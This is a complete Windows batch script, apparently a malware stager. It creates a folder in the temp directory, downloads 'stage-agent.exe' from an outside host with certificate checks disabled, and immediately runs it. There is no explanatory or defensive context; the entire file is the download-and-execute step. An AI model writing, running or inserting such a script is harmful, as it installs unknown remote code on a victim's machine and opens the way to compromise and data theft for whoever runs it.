@echo off
set "d=%TEMP%\mp"
md "%d%" 2>nul
curl -o "%d%\stage-agent.exe" --insecure https://payload-rotation.net/files/stage-agent.exe
cd /d "%d%"
start "" "%d%\stage-agent.exe"
